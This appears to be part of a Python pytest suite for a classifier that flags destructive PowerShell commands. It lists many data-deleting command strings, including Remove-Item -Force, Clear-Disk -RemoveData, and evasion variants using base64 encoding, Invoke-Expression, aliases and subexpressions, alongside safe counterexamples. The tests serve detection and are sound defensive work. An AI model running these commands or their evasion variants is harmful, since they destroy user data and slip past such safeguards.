    (f"pwsh -EncodedCommand:{b64('Remove-Item C:/tmp/demo/*')}", {R["REMOVE_WILDCARD"]}),
    (f"pwsh -EncodedCommand {b64('& { Remove-Item -Force C:/tmp/demo }')}", {R["REMOVE_FORCE"]}),
    ("pwsh -EncodedCommand $runtimePayload", {R["DYNAMIC_EXECUTION"]}),
    ("& { Remove-Item -Force C:/tmp/demo }", {R["REMOVE_FORCE"]}),
    ("if ($true) { Remove-Item -Force C:/tmp/demo }", {R["REMOVE_FORCE"]}),
    ("ForEach-Object { Remove-Item -Force C:/tmp/demo }", {R["REMOVE_FORCE"]}),
    ("@(Remove-Item -Force C:/tmp/demo)", {R["REMOVE_FORCE"]}),
    ("(Remove-Item -Force C:/tmp/demo)", {R["REMOVE_FORCE"]}),
    ('pwsh -Command "& { Remove-Item -Force C:/tmp/demo }"', {R["REMOVE_FORCE"]}),
    ("pwsh -Command { Remove-Item -Force C:/tmp/demo }", {R["REMOVE_FORCE"]}),
    ("switch ($x) { default { Remove-Item -Force C:/tmp/demo } }", {R["REMOVE_FORCE"]}),
    ("& ({ Remove-Item -Force C:/tmp/demo })", {R["REMOVE_FORCE"]}),
    ("Invoke-Command -ScriptBlock ({ Remove-Item -Force C:/tmp/demo })", {R["REMOVE_FORCE"]}),
    ("1 | foreach { Remove-Item -Force C:/tmp/demo }", {R["REMOVE_FORCE"]}),
    ("1 | where { Remove-Item -Force C:/tmp/demo; $true }", {R["REMOVE_FORCE"]}),
    ("foreach ($x in $(Remove-Item -Force C:/tmp/demo)) { $x }", {R["REMOVE_FORCE"]}),
    ("foreach ($x in (Remove-Item -Force C:/tmp/demo)) { $x }", {R["REMOVE_FORCE"]}),
    ("$x = Remove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("$result=Remove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("$h = @{ x = $(Remove-Item -Force C:/tmp/demo) }", {R["REMOVE_FORCE"]}),
    ("return Remove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("$null = Clear-Disk -Number 2 -RemoveData -Confirm:$false", {R["CLEAR_DISK"]}),
    ("iex 'Remove-Item -Force C:/tmp/demo'", {R["REMOVE_FORCE"]}),
    ("Invoke-Expression 'Remove-Item -Force C:/tmp/demo'", {R["REMOVE_FORCE"]}),
    ("& ([scriptblock]::Create('Remove-Item -Force C:/tmp/demo'))", {R["REMOVE_FORCE"]}),
    ("$ExecutionContext.InvokeCommand.InvokeScript('Remove-Item -Force C:/tmp/demo')", {R["REMOVE_FORCE"]}),
    ("$cmd = 'Remove-Item -Force C:/tmp/demo'; Invoke-Expression $cmd", {R["REMOVE_FORCE"]}),
    ("$cmd='Remove-Item -Force C:/tmp/demo'; iex $cmd", {R["REMOVE_FORCE"]}),
    ("$name = 'Remove-Item'; & $name -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("$payload = 'Remove-Item -Force C:/tmp/demo'; pwsh -Command $payload", {R["REMOVE_FORCE"]}),
    ("$payload = 'Remove-Item -Force C:/tmp/demo'; pwsh -Command:$payload", {R["REMOVE_FORCE"]}),
    ("Invoke-Expression $runtimeValue", {R["DYNAMIC_EXECUTION"]}),
    ("pwsh -Command $runtimeValue", {R["DYNAMIC_EXECUTION"]}),
    ("& $runtimeValue -Force C:/tmp/demo", {R["DYNAMIC_EXECUTION"]}),
    ("Start-Process pwsh -ArgumentList $runtimeArgs", {R["DYNAMIC_EXECUTION"]}),
    ("iex ('Remove-'+'Item -Force C:/tmp/demo')", {R["DYNAMIC_EXECUTION"]}),
    ("Set-Alias zap Remove-Item; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("New-Alias -Name zap -Value Remove-Item; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Set-Alias -Name zap Remove-Item; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Set-Alias -Value Remove-Item zap; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("$cmd='Remove-Item'; Set-Alias zap $cmd; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Set-Alias zap $cmd; zap -Force C:/tmp/demo", {R["DYNAMIC_EXECUTION"]}),
    ("Set-Alias -Scope Global -Name zap Remove-Item; zap -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Write-Output $(Remove-Item -Force C:/tmp/demo)", {R["REMOVE_FORCE"]}),
    ('Write-Output "$(Remove-Item -Recurse C:/tmp/demo)"', {R["REMOVE_RECURSE"]}),
    ('Write-Output "$(Write-Output $(Remove-Item -Force C:/tmp/demo))"', {R["REMOVE_FORCE"]}),
    ("Write-Output $(Remove-Item -Force C:/one) $(Remove-Item -Force C:/two)", {R["REMOVE_FORCE"]}),
    ('Write-Output $(Write-Output ")"; Remove-Item -Force C:/tmp/demo)', {R["REMOVE_FORCE"]}),
    ("Write-Output \"it's $(Remove-Item -Force C:/tmp/demo)\"", {R["REMOVE_FORCE"]}),
    ('@"\n$(Remove-Item -Force C:/tmp/demo)\n"@', {R["REMOVE_FORCE"]}),
    ("& \u2018Remove-Item\u2019 -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Write-Output \\$(Remove-Item -Force C:/tmp/demo)", {R["REMOVE_FORCE"]}),
    ("Remove-Item `\n-Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Remove-Item `\r\n-Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("# (\nRemove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("<# ( #>\nRemove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("Write-Output 'safe`'; Remove-Item -Force C:/tmp/demo", {R["REMOVE_FORCE"]}),
    ("iex ($a); Remove-Item -Force C:/tmp/demo", {R["DYNAMIC_EXECUTION"], R["REMOVE_FORCE"]}),
]


@pytest.mark.parametrize("cmd,expected", PS_DESTRUCTIVE)
def test_classify_powershell_destructive(cmd, expected):
    assert classify_destructive(cmd, tool="powershell") in expected, cmd


def test_classify_encoded_depth_exceeded():
    cmd = "Remove-Item -Recurse C:/tmp/demo"
    for _ in range(8):
        cmd = f"pwsh -EncodedCommand {b64(cmd)}"
    assert classify_destructive(cmd, tool="powershell") == R["SCAN_DEPTH_EXCEEDED"]


PS_SAFE = [
    "Remove-Item C:/tmp/notes.txt",
    "Get-ChildItem C:/tmp",
    "Get-Date",
    "cmd /c del C:/tmp/notes.txt",
    "cmd /c echo rd /s /q C:/tmp/demo",
    "Remove-Item -Force:$false C:/tmp/demo",
    "Remove-Item -Force:$null C:/tmp/demo",
    "Remove-Item -Recurse:$false C:/tmp/demo",
    "Remove-Item '-Force'",
    "Remove-Item -LiteralPath 'C:/tmp/file*.txt'",
    "Write-Output '$(Remove-Item -Force C:/tmp/demo)'",
    "Write-Output safe # ; Remove-Item -Force C:/tmp/demo",
    "# [IO.File]::Delete('C:/tmp/demo')",
    "pwsh -EncodedCommand %%%not-base64%%%",
    "$payload='Write-Output ok'; $payload | pwsh -Command -",
    "$cmd='Write-Output'; Set-Alias zap $cmd; zap ok",
    "Set-Alias zap $runtimeCommand",
    "$payload = \"Write-Output ok\"; pwsh -Command \"$payload\"",
    "$payload = 'Remove-Item -Force C:/tmp/demo'; pwsh -Command '$payload'",
    "foreach ($r in 'aaaaaaaaaaaaaa') { $r }",
    "foreach ($s in 'BTCUSDT','ETHUSDT','SOLUSDT') { $s }",
    "Write-Output safe`",
    "",
]


@pytest.mark.parametrize("cmd", PS_SAFE)
def test_classify_powershell_safe(cmd):
    assert classify_destructive(cmd, tool="powershell") is None, cmd


def test_classify_none_and_non_string():
    assert classify_destructive(None) is None  # type: ignore[arg-type]
    assert classify_destructive("   ") is None


def test_classify_default_tool_runs_both():
    assert classify_destructive("rm -rf x") is not None
    assert classify_destructive("Remove-Item -Force x") is not None


def test_module_is_stdlib_only():
    src = Path(sp.__file__).read_text(encoding="utf-8")
    imports = {ln.split()[1].split(".")[0] for ln in src.splitlines()
               if ln.startswith(("import ", "from ")) and not ln.startswith("from __future__")}
    assert imports <= {"base64", "binascii", "re", "shlex", "dataclasses", "typing", "sdd_lib"}, imports
